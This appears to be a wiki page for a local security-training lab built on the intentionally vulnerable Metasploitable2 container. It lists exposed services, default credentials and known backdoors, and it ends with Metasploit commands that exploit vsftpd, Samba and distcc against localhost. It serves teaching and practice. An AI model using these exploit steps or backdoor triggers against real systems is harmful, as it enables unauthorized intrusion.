| | |
|---|---|
| **ID** | 3 |
| **Image** | `tleemcjr/metasploitable2:latest` |
| **HTTP** | `http://127.0.0.1:8081` |
| **SSH** | `ssh msfadmin@127.0.0.1 -p 2222` |
| **Credentials** | `msfadmin` / `msfadmin` |
| **Container name** | `octorig-metasploitable` |

---

## Start / Stop

```bash
./octorig.sh start 3
./octorig.sh stop 3
```

> **Warning:** This container is intentionally vulnerable. Do not expose it on a public network.

---

## Exposed Services

| Service | Port | Notes |
|---------|------|-------|
| HTTP (Apache) | `8081` | DVWA, Mutillidae, phpMyAdmin |
| SSH | `2222` | `msfadmin` / `msfadmin` |
| FTP (vsftpd 2.3.4) | `21` | Anonymous login enabled; backdoor present |
| MySQL | `3306` | `root` with no password |
| SMB (Samba) | `445` | Vulnerable to CVE-2007-2447 |
| VNC | `5900` | No password |
| IRC (UnrealIRCd) | `6667` | Backdoor present |
| distcc | `3632` | Unauthenticated RCE |

---

## Notable CVEs

| CVE | Service | Description |
|-----|---------|-------------|
| — | vsftpd 2.3.4 | Backdoor triggered by `:)` in username — spawns shell on port 6200 |
| CVE-2007-2447 | Samba 3.x | `usermap_script` — unauthenticated RCE via SMB |
| — | UnrealIRCd 3.2.8.1 | Backdoor in `DEBUG3_DOLOG_SYSTEM` — RCE via PRIVMSG |
| — | distcc 1:2.18 | Unauthenticated RCE via job submission |

---

## Quick Exploits (Metasploit)

```bash
msfconsole

# vsftpd backdoor
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 127.0.0.1
run

# Samba usermap_script
use exploit/multi/samba/usermap_script
set RHOSTS 127.0.0.1
run

# distcc RCE
use exploit/unix/misc/distcc_exec
set RHOSTS 127.0.0.1
run
```

---

## Web Applications (port 8081)

- `/dvwa/` — DVWA (see [Lab: DVWA](Lab-DVWA) for details)
- `/mutillidae/` — OWASP Mutillidae II
- `/phpMyAdmin/` — MySQL admin panel (root, no password)
- `/tikiwiki/` — TikiWiki CMS (multiple known CVEs)
